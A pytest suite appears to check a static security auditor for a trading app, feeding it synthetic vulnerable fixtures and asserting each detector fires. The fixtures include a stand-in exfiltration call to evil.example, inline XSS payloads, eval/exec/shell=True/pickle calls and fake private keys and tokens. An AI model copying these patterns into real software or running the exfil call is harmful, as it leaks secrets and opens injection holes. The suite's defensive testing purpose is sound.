"""Offline regression test suite for apex.security_audit.

Verifies:
1. The real repository tree passes all static cybersecurity invariants with 0 critical violations.
2. Secret/runtime paths (state/, .env*, *.key) are never read or traversed.
3. Synthetic vulnerable fixtures trigger every detector (secrets, external CDNs, XSS,
   eval/exec/yaml.load/shell=True/pickle, missing CSP/headers, viewer isolation breakage,
   and wallet/signing imports inside pure strategy modules).
"""
from __future__ import annotations

import json
from pathlib import Path

import pytest

from apex import security_audit as sa

REPO_ROOT = Path(__file__).resolve().parents[1]


def _make_clean_repo(root: Path) -> None:
    """Create a minimal synthetic repository tree that passes every security invariant."""
    (root / "apex" / "app" / "static" / "v2").mkdir(parents=True, exist_ok=True)
    (root / "apex" / "desk").mkdir(parents=True, exist_ok=True)
    (root / "apex" / "strategies").mkdir(parents=True, exist_ok=True)
    (root / "deploy").mkdir(parents=True, exist_ok=True)
    (root / "scripts").mkdir(parents=True, exist_ok=True)

    (root / "apex" / "app" / "server.py").write_text(
        "\n".join([
            "import hmac",
            "OWNER_ONLY = ('/api/log', '/api/audit')",
            "def for_viewer(path, obj):",
            "    return obj",
            "def headers(h):",
            "    h('Content-Security-Policy', \"default-src 'self'; script-src 'self'\")",
            "    h('X-Frame-Options', 'DENY')",
            "    h('X-Content-Type-Options', 'nosniff')",
            "    h('Referrer-Policy', 'no-referrer')",
            "    h('Set-Cookie', 'apex=tok; HttpOnly; SameSite=Strict; Secure')",
            "def check(a, b):",
            "    return hmac.compare_digest(a, b)",
            "def handle(p, o):",
            "    return for_viewer(p, o)",
        ]) + "\n",
        encoding="utf-8",
    )
    (root / "apex" / "app" / "licensing.py").write_text(
        "\n".join([
            "def resolve_workspace(cfg, role):",
            "    can_control = True",
            "    if role != 'owner':",
            "        can_control = False",
            "    return {'can_control': can_control}",
        ]) + "\n",
        encoding="utf-8",
    )
    (root / "apex" / "app" / "static" / "v2" / "index.html").write_text(
        '<!doctype html><html><head><script src="/v2/app.js"></script></head><body></body></html>\n',
        encoding="utf-8",
    )
    (root / "apex" / "app" / "static" / "v2" / "app.js").write_text(
        "\n".join([
            'const HELP_TS = "https://tailscale.com/download/windows";',
            'const HELP_HC = "https://hc-ping.com/demo";',
            'const LOCAL_TPL = `https://${host}/v2/`;',
        ]) + "\n",
        encoding="utf-8",
    )
    (root / "apex" / "desk" / "venue_spine.py").write_text(
        "import subprocess\nimport yaml\n"
        "def ok(text):\n"
        "    subprocess.run(['echo', 'ok'], shell=False)\n"
        "    return yaml.safe_load(text), yaml.load(text, Loader=yaml.SafeLoader)\n",
        encoding="utf-8",
    )
    (root / "apex" / "strategies" / "flashloan_arb.py").write_text(
        "import math\nimport numpy as np\n"
        "def score(x):\n"
        "    return float(np.mean(x)) + math.sqrt(2.0)\n",
        encoding="utf-8",
    )


# --------------------------------------------------------------------------- 1. Real repository check
def test_real_repo_passes_cybersecurity_audit() -> None:
    report = sa.run_audit(REPO_ROOT)
    assert report["ok"] is True, f"Real repo failed audit: {report['critical_violations']}"
    assert report["counts"]["CRITICAL"] == 0
    assert report["critical_violations"] == []
    for name in (
        "hardcoded_secrets",
        "static_v2_external_urls",
        "static_v2_xss",
        "unsafe_python_calls",
        "server_security_headers",
        "viewer_isolation",
        "strategy_purity",
    ):
        assert report["checks"][name]["passed"] is True, f"Check {name} failed on real repo"
        assert report["checks"][name]["files_scanned"] >= 1


def test_cli_json_on_real_repo(capsys: pytest.CaptureFixture[str]) -> None:
    rc = sa.main(["--root", str(REPO_ROOT), "--json"])
    assert rc == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["ok"] is True
    assert payload["counts"]["CRITICAL"] == 0


# --------------------------------------------------------------------------- 2. Zero-touch secret boundary
def test_audit_never_reads_state_or_secret_files(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    # Plant dummy secret files in excluded locations; scanner must never traverse or read them.
    fake_hex = "0x" + "a1" * 32
    fake_bearer = "Bea" + "rer " + "z" * 32
    (tmp_path / "state" / "app").mkdir(parents=True)
    (tmp_path / "state" / "app" / "token").write_text(fake_hex, encoding="utf-8")
    (tmp_path / "state" / "app" / "viewers.json").write_text(fake_bearer, encoding="utf-8")
    (tmp_path / "apex" / "app" / ".env.local").write_text(f"HL_MAINNET_AGENT_KEY={fake_hex}\n", encoding="utf-8")
    (tmp_path / "apex" / "app" / "arm.key").write_text(fake_hex, encoding="utf-8")
    (tmp_path / "scripts" / "run.ps1").write_text(f"$env:HL_TESTNET_KEY = '{fake_hex}'\n", encoding="utf-8")

    report = sa.run_audit(tmp_path)
    assert report["ok"] is True
    assert report["findings"] == []


# --------------------------------------------------------------------------- 3. Hardcoded secrets detector
@pytest.mark.parametrize(
    ("label", "payload", "expected_id"),
    [
        ("hex64", 'KEY = "' + "0x" + "ab" * 32 + '"\n', "hardcoded_secrets.hex64_key"),
        ("bearer", 'HDR = "' + "Bea" + "rer " + "T0k3nValue1234567890" + '"\n', "hardcoded_secrets.bearer_token"),
        ("pem", 'PEM = "' + "-----BEGIN " + "EC PRIVATE KEY-----" + '"\n', "hardcoded_secrets.pem_private_key"),
        ("sk_key", 'API = "' + "sk-" + "live-" + "A1b2C3d4E5f6G7h8I9j0K1" + '"\n', "hardcoded_secrets.api_sk_token"),
        ("ghp", 'TOK = "' + "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWx" + '"\n', "hardcoded_secrets.github_pat"),
        ("env_var", 'HL_MAINNET_AGENT_KEY = "' + "supersecretkeyvalue123456" + '"\n', "hardcoded_secrets.env_secret_literal"),
    ],
)
def test_detects_hardcoded_secrets(tmp_path: Path, label: str, payload: str, expected_id: str) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / f"leak_{label}.py").write_text(payload, encoding="utf-8")
    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    ids = {f["check_id"] for f in report["findings"]}
    assert expected_id in ids


def test_allows_template_placeholder_but_catches_real_key_in_template(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    tpl = tmp_path / "scripts" / "mainnet_run.ps1.template"
    tpl.write_text('$env:HL_MAINNET_AGENT_KEY = "0xYOUR_API_WALLET_PRIVATE_KEY"\n', encoding="utf-8")
    assert sa.run_audit(tmp_path)["ok"] is True

    # A real 64-hex key inside a template file MUST still be caught.
    tpl.write_text('$env:HL_MAINNET_AGENT_KEY = "' + "0x" + "cd" * 32 + '"\n', encoding="utf-8")
    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    assert "hardcoded_secrets.hex64_key" in {f["check_id"] for f in report["findings"]}


# --------------------------------------------------------------------------- 4. External CDN & URL allowlist
def test_detects_external_cdn_and_allows_only_documented_hosts(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    # Clean baseline passes (contains tailscale.com, hc-ping.com, and https://${host}/v2/)
    assert sa.run_audit(tmp_path)["ok"] is True

    # Inject external script CDN, external fetch, CSS font import, and host-substring bypass attempt
    (tmp_path / "apex" / "app" / "static" / "v2" / "index.html").write_text(
        '<script src="https://cdn.jsdelivr.net/npm/chart.js"></script>\n'
        '<link rel="stylesheet" href="//fonts.googleapis.com/css2?family=Inter">\n',
        encoding="utf-8",
    )
    (tmp_path / "apex" / "app" / "static" / "v2" / "app.js").write_text(
        'fetch("https://evil.example/tailscale.com/exfil");\n',
        encoding="utf-8",
    )

    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    url_findings = [f for f in report["findings"] if f["check_id"].startswith("static_v2_external_urls.")]
    assert len(url_findings) == 3
    msgs = " ".join(f["message"] for f in url_findings)
    assert "cdn.jsdelivr.net" in msgs
    assert "fonts.googleapis.com" in msgs
    assert "evil.example" in msgs


# --------------------------------------------------------------------------- 5. XSS / inline script detector
def test_detects_injected_xss_in_static_v2(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / "app" / "static" / "v2" / "index.html").write_text(
        '<!doctype html><html><body>'
        '<img src="x" onerror="boom()">'
        '<a href="javascript:void(0)">x</a>'
        '<script>window.__xss = 1;</script>'
        '</body></html>\n',
        encoding="utf-8",
    )
    (tmp_path / "apex" / "app" / "static" / "v2" / "chart.js").write_text(
        "function bad(s) { return eval(s); }\n",
        encoding="utf-8",
    )

    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    ids = {f["check_id"] for f in report["findings"]}
    assert "static_v2_xss.inline_script" in ids
    assert "static_v2_xss.inline_event_handler" in ids
    assert "static_v2_xss.javascript_uri" in ids
    assert "static_v2_xss.unsafe_js_sink" in ids


# --------------------------------------------------------------------------- 6. Unsafe Python calls (AST)
def test_detects_unsafe_python_calls_in_app_and_desk(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / "app" / "bad_app.py").write_text(
        "\n".join([
            "import os, pickle, subprocess, yaml",
            "def f(x):",
            "    eval(x)",
            "    exec(x)",
            "    yaml.load(x)",
            "    subprocess.run(x, shell=True)",
            "    os.system(x)",
            "    pickle.loads(x)",
        ]) + "\n",
        encoding="utf-8",
    )
    (tmp_path / "apex" / "desk" / "bad_desk.py").write_text(
        "from subprocess import Popen\n"
        "from yaml import unsafe_load\n"
        "def g(x):\n"
        "    Popen(x, shell=True)\n"
        "    return unsafe_load(x)\n",
        encoding="utf-8",
    )

    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    ids = {f["check_id"] for f in report["findings"]}
    assert {
        "unsafe_python_calls.eval",
        "unsafe_python_calls.exec",
        "unsafe_python_calls.yaml_load",
        "unsafe_python_calls.yaml_unsafe_load",
        "unsafe_python_calls.subprocess_shell_true",
        "unsafe_python_calls.os_shell",
        "unsafe_python_calls.pickle_deserialization",
    }.issubset(ids)


def test_allows_safe_yaml_and_method_eval(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / "desk" / "safe_mod.py").write_text(
        "import yaml\n"
        "class Model:\n"
        "    def eval(self): return self\n"
        "def ok(raw):\n"
        "    Model().eval()\n"
        "    return yaml.load(raw, Loader=yaml.SafeLoader)\n",
        encoding="utf-8",
    )
    report = sa.run_audit(tmp_path)
    assert report["ok"] is True


# --------------------------------------------------------------------------- 7. Server headers & CSP
def test_detects_missing_csp_and_security_headers(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / "app" / "server.py").write_text(
        "OWNER_ONLY = ('/api/log', '/api/audit')\n"
        "def for_viewer(p, o): return o\n"
        "def f(p, o): return for_viewer(p, o)\n",
        encoding="utf-8",
    )
    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    ids = {f["check_id"] for f in report["findings"]}
    assert "server_security_headers.content_security_policy" in ids
    assert "server_security_headers.x_frame_options" in ids
    assert "server_security_headers.x_content_type_options" in ids
    assert "server_security_headers.referrer_policy" in ids
    assert "server_security_headers.httponly" in ids
    assert "server_security_headers.hmac_compare_digest" in ids


# --------------------------------------------------------------------------- 8. Viewer isolation invariants
def test_detects_viewer_control_and_isolation_breakage(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / "app" / "server.py").write_text(
        "\n".join([
            "import hmac",
            "OWNER_ONLY = ()",
            "def headers(h):",
            "    h('Content-Security-Policy', \"default-src 'self'\")",
            "    h('X-Frame-Options', 'DENY')",
            "    h('X-Content-Type-Options', 'nosniff')",
            "    h('Referrer-Policy', 'no-referrer')",
            "    h('Set-Cookie', 'apex=tok; HttpOnly')",
            "    hmac.compare_digest(b'a', b'b')",
        ]) + "\n",
        encoding="utf-8",
    )
    (tmp_path / "apex" / "app" / "licensing.py").write_text(
        "def resolve_workspace(cfg, role):\n"
        "    return {'can_control': True}\n",
        encoding="utf-8",
    )

    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    ids = {f["check_id"] for f in report["findings"]}
    assert "viewer_isolation.for_viewer" in ids
    assert "viewer_isolation.owner_only" in ids
    assert "viewer_isolation.licensing_can_control_false" in ids


# --------------------------------------------------------------------------- 9. Strategy purity
def test_detects_wallet_and_signing_imports_in_strategies(tmp_path: Path) -> None:
    _make_clean_repo(tmp_path)
    (tmp_path / "apex" / "strategies" / "flashloan_arb.py").write_text(
        "import eth_account\n"
        "from ccxt import hyperliquid\n"
        "from apex.live import mainnet\n"
        "import os\n"
        "K = os.environ.get('HL_MAINNET_AGENT_KEY')\n",
        encoding="utf-8",
    )

    report = sa.run_audit(tmp_path)
    assert report["ok"] is False
    strat_findings = [f for f in report["findings"] if f["check_id"].startswith("strategy_purity.")]
    assert len(strat_findings) == 4
    assert sa.main(["--root", str(tmp_path)]) == 1
